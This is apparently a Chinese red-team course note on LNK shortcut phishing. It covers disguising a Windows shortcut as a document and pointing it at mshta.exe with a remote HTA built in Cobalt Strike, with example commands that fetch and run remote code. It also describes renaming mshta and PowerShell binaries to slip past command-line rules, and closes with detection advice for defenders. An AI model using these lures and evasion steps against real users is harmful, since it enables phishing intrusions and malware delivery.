---
tags: [安全, 红队, 待核对]
---

# LNK 快捷方式钓鱼

LNK 快捷方式钓鱼是把 Windows 快捷方式当作投递载体：`.lnk` 的「目标」字段写成 `mshta.exe` 加远程 HTA 地址，图标改成文档样式，受害者双击后由系统白程序取回并执行远端代码，投递物本身不含恶意逻辑。

## 快捷方式靠三个属性完成伪装

快捷方式是配置而不是可执行体，投递前只改三项：

- **目标（Target）**：`C:\Windows\System32\mshta.exe` 加远程 HTA 的 URL。必须写绝对路径，相对路径受工作目录影响，目标机解析不到时就「双击没反应」。
- **图标位置（IconLocation）**：属性 → 更改图标，指向 `shell32.dll`、`imageres.dll` 里的 PDF、Word、图片图标，文件名同时起成 `发票.pdf.lnk` 这种像文档的名字。
- **运行方式**：设成最小化，启动瞬间的黑框一闪而过，配合文件名，受害者很难意识到点的是快捷方式。

只改图标还不够：资源管理器仍会给 `.lnk` 加箭头，扩展名也可能露出来，所以还要用 [[RLO 后缀伪装]] 把真实后缀挤到显示名之后，或依赖系统「隐藏已知文件类型的扩展名」的默认值。

## 目标字段里放 mshta 加一个 URL

最短的链是 `mshta.exe <URL>`。mshta 是 HTA（HTML Application）的宿主，把 HTA 当本地网页跑，脚本里可以是 VBScript、JScript，也可以再起 PowerShell。结构示意：

- 直接执行：`C:\Windows\System32\mshta.exe http://<靶机>/x.hta`
- 改副本再执行：`cmd /c copy C:\Windows\System32\mshta.exe ms.exe & ms.exe http://<靶机>/x.hta`

HTA 另行生成：Cobalt Strike（下称 CS）的 `Attacks → Packages → HTML Application` 产出文件，再由 `Web Drive by → Host file` 托管成 URL，LNK 的「目标」只写这个 URL。工序是：建快捷方式、生成并上传 HTA、改目标、改图标，再打包投递。

用 mshta 而非直接指向某个 exe，理由有三层：它是带签名的系统白程序，命令行里出现的就是它；HTA 是文本，静态引擎抓不到 PE 特征；受害者只认为在「打开一份文档」。

## 体积分离：本地只留一个指针

这套手法最值得记的一点，是投递物与载荷在物理上分开：

- `.lnk` 通常只有几百字节到几 KB，实质就是一个 URL；邮件网关按体积与类型筛，附件里没有 exe，也没有脚本全文。
- 真正的代码在远端 HTA 里，改一行 URL 就换一套 payload，不必重做附件。
- 链条可叠成多层：`.lnk` → 远端 `.hta` → 再由 HTA 拉 shellcode 或后门；换掉任一层，已投递的文件都不用动。
- 静态检测看到的是 LNK 属性字段与 HTA 文本，两者都能改得「不像恶意」：HTA 可混淆，URL 可藏在正常域名路径下。

同样的分离在文档类里是改关系文件指向远端模版（[[Office 文档钓鱼]]），在二进制类里是 shellcode 与加载器分开（[[ShellCode 分离加载与传输通道]]）；[[CHM 电子书钓鱼]]、[[自解压与捆绑打包]] 是同一模式的外壳。

## mshta 与 PowerShell 被拦时的处理

[免杀](https://attack.mitre.org/tactics/TA0005/)被拆成「代码混淆」与「绕过文件监控」两块，落到 LNK 上是三个拦截点：

1. **mshta 被拦**：把 `mshta.exe` 复制成 `ms.exe` 再执行，命令行里不再出现 mshta 字样；单发 `copy` 加执行，命令审计仍能串起两条，所以合成一条：`cmd /c copy ... & ms.exe <URL>`。
2. **脚本代码被拦**：CS 生成的 HTA 有 VBA 代码模式与 PowerShell 代码模式，对应做法是脚本混淆；混淆过的 HTA 前后必须补上 HTML 调用代码，否则 mshta 打开是白页，看起来像「文件坏了」而不是被拦。
3. **PowerShell 被拦**：同理，把 `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` 复制成 `p.exe` 再调用。

边界很清楚：改名既不换哈希也不换签名，只绕过命令行字符串匹配，父子进程链（`p.exe` → 落地文件 → 外连）依然完整。教材的定位是「临时过掉已部署的规则」，而非持久免杀，再往上要落到 [[免杀对象与免杀目标]]、[[白加黑与签名程序劫持]]。

## 投递后常见的失败表现

- 双击没反应：mshta 起不来（AppLocker 等限制）、URL 不可达、目标不出网。
- 双击弹安全警告：文件带 Mark-of-the-Web，实践中常装进压缩包或 ISO 再投递。
- 能执行但不上线：与载体无关，卡在 [C2](https://attack.mitre.org/tactics/TA0011/) 流量或回连方向（[[C2 流量隐匿]]）。

## 防守侧从快捷方式本身入手

- 解析 `.lnk` 的 `TargetPath`、`Arguments`、`IconLocation`：目标落在 `mshta.exe`、`cmd.exe`、`powershell.exe`、`wscript.exe` 一类解释器上，参数又带 http(s) 或 UNC 地址的，基本可直接判可疑。
- 主机侧盯 `mshta.exe` 的网络连接与子进程：拉完远程 HTA 通常会再起 PowerShell 或写出临时文件，应急时按时间排序翻临时目录里新生成的 `.hta`、`.tmp`。
- 邮件与终端两侧都要看：投递物干净不等于安全，[[钓鱼邮件定性排查]]、[[恶意文件与蠕虫分析]] 对这类「只有指针」的样本要按行为链判断。

来源：第 205、206 天讲义；本日无视频笔记。相关：[[RLO 后缀伪装]]、[[CHM 电子书钓鱼]]、[[自解压与捆绑打包]]、[[Office 文档钓鱼]]

[[安全|返回安全]]

![[安全概念索引#邮件与文件交付|专题导航]]
